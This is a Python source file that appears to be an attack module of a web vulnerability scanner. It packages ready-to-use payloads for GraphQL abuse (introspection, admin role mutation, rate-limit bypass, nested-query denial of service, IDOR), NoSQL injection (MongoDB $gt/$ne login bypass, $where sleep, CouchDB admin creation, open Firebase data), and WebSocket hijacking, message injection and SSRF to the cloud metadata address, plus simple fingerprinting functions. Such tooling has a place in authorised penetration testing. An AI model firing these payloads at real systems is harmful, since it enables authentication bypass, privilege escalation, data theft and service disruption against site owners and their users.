import re
from typing import Dict, List, Any


class GraphQLNoSQLWSExploits:
    """GraphQL Advanced, NoSQL Injection, and WebSocket attack module."""

    def generate_graphql_exploits(self) -> List[Dict]:
        return [
            {
                'name': 'Introspection Query',
                'payload': '{"query":"{__schema{types{name fields{name type{name}}}}}"}',
                'detection': 'full schema leaked',
                'severity': 'HIGH',
                'type': 'graphql',
            },
            {
                'name': 'Mutation Attack',
                'payload': '{"query":"mutation{updateUser(id:1, role:\"admin\"){id role}}"}',
                'detection': 'user role changed',
                'severity': 'CRITICAL',
                'type': 'graphql',
            },
            {
                'name': 'Batch Query for Rate Limit Bypass',
                'payload': '[{"query":"{user(id:1){email}}"},{"query":"{user(id:2){email}}"},{"query":"{user(id:3){email}}"}]',
                'detection': 'multiple users returned in single request',
                'severity': 'HIGH',
                'type': 'graphql',
            },
            {
                'name': 'Alias Brute Force',
                'payload': '{"query":"{a1:user(id:1){email} a2:user(id:2){email} a3:user(id:3){email}}"}',
                'detection': 'multiple users via aliases',
                'severity': 'HIGH',
                'type': 'graphql',
            },
            {
                'name': 'Nested Query DoS',
                'payload': '{"query":"{user{friends{friends{friends{friends{name}}}}}}"}',
                'detection': 'server timeout or crash',
                'severity': 'HIGH',
                'type': 'graphql',
            },
            {
                'name': 'IDOR via GraphQL',
                'payload': '{"query":"{user(id: 2) { email, password, role }}"}',
                'detection': 'other user data returned',
                'severity': 'CRITICAL',
                'type': 'graphql',
            },
            {
                'name': 'Field Suggestion Abuse',
                'payload': '{"query":"{user { pass }}"}',
                'detection': 'error suggests "password" field exists',
                'severity': 'MEDIUM',
                'type': 'graphql',
            },
            {
                'name': 'Subscription Hijacking',
                'payload': 'subscription { onMessage { content, sender } }',
                'detection': 'receive real-time messages from other users',
                'severity': 'HIGH',
                'type': 'graphql',
            },
        ]

    def generate_nosql_exploits(self) -> List[Dict]:
        return [
            {
                'name': 'MongoDB Authentication Bypass',
                'payload': '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
                'detection': 'login without valid credentials',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
            {
                'name': 'MongoDB $where Injection',
                'payload': '{"$where": "sleep(5000)"}',
                'detection': '5 second delay',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
            {
                'name': 'MongoDB $regex Data Extraction',
                'payload': '{"username": {"$regex": "^a"}}',
                'detection': 'enumerate usernames starting with "a"',
                'severity': 'HIGH',
                'type': 'nosql',
            },
            {
                'name': 'MongoDB $ne Bypass',
                'payload': '{"username": {"$ne": ""}, "password": {"$ne": ""}}',
                'detection': 'login with any non-empty credentials',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
            {
                'name': 'MongoDB Operator Injection in JSON',
                'payload': '{"email": "victim@email.com", "password": {"$gt": ""}}',
                'detection': 'password bypass',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
            {
                'name': 'CouchDB Authentication Bypass',
                'payload': 'PUT /_users/org.couchdb.user:attacker {"password": "pass", "roles": ["_admin"]}',
                'detection': 'admin user created',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
            {
                'name': 'Firebase Data Exposure',
                'payload': 'Access /.json endpoint without authentication',
                'detection': 'database contents exposed',
                'severity': 'CRITICAL',
                'type': 'nosql',
            },
        ]

    def generate_websocket_exploits(self) -> List[Dict]:
        return [
            {
                'name': 'Cross-Site WebSocket Hijacking (CSWSH)',
                'description': 'Open WebSocket from malicious page',
                'payload': 'new WebSocket("wss://target.com/ws") from evil.com',
                'detection': 'WebSocket connection established from attacker origin',
                'severity': 'HIGH',
                'type': 'websocket',
            },
            {
                'name': 'WebSocket Message Injection',
                'description': 'Inject malicious messages into WebSocket',
                'payload': 'ws.send({"action":"admin","cmd":"delete_user","id":1})',
                'detection': 'admin action performed via WebSocket',
                'severity': 'CRITICAL',
                'type': 'websocket',
            },
            {
                'name': 'WebSocket SSRF',
                'description': 'Make server connect to internal service via WebSocket',
                'payload': 'ws.send({"url":"http://169.254.169.254/latest/meta-data/"})',
                'detection': 'internal data returned via WebSocket',
                'severity': 'CRITICAL',
                'type': 'websocket',
            },
            {
                'name': 'WebSocket Downgrade',
                'description': 'Force WebSocket to use unencrypted ws:// instead of wss://',
                'payload': 'Connect to ws:// instead of wss://',
                'detection': 'unencrypted WebSocket established',
                'severity': 'MEDIUM',
                'type': 'websocket',
            },
        ]

    def detect_graphql(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        
        if 'graphql' in body.lower() or '__schema' in body.lower():
            findings.append({
                'type': 'graphql_detected',
                'severity': 'HIGH',
                'detail': 'GraphQL endpoint detected',
                'confidence': 0.8,
            })
        
        if '__schema' in body or '__type' in body:
            findings.append({
                'type': 'graphql_introspection',
                'severity': 'HIGH',
                'detail': 'GraphQL introspection enabled — full schema exposed',
                'confidence': 0.9,
            })
        
        return findings

    def detect_nosql(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        
        nosql_indicators = ['mongodb', 'mongo', 'couchdb', 'couch', 'firebase', 'rethinkdb']
        for indicator in nosql_indicators:
            if indicator in body.lower():
                findings.append({
                    'type': 'nosql_detected',
                    'severity': 'MEDIUM',
                    'detail': f'{indicator.title()} detected — test for NoSQL injection',
                    'confidence': 0.6,
                })
                break
        
        return findings

    def detect_websocket(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        
        if 'websocket' in body.lower() or 'ws://' in body.lower() or 'wss://' in body.lower():
            findings.append({
                'type': 'websocket_detected',
                'severity': 'MEDIUM',
                'detail': 'WebSocket detected — test for CSWSH and message injection',
                'confidence': 0.7,
            })
        
        h = {k.lower(): v for k, v in headers.items()}
        if 'upgrade' in h and 'websocket' in h.get('upgrade', '').lower():
            findings.append({
                'type': 'websocket_upgrade',
                'severity': 'MEDIUM',
                'detail': 'WebSocket upgrade header detected',
                'confidence': 0.8,
            })
        
        return findings
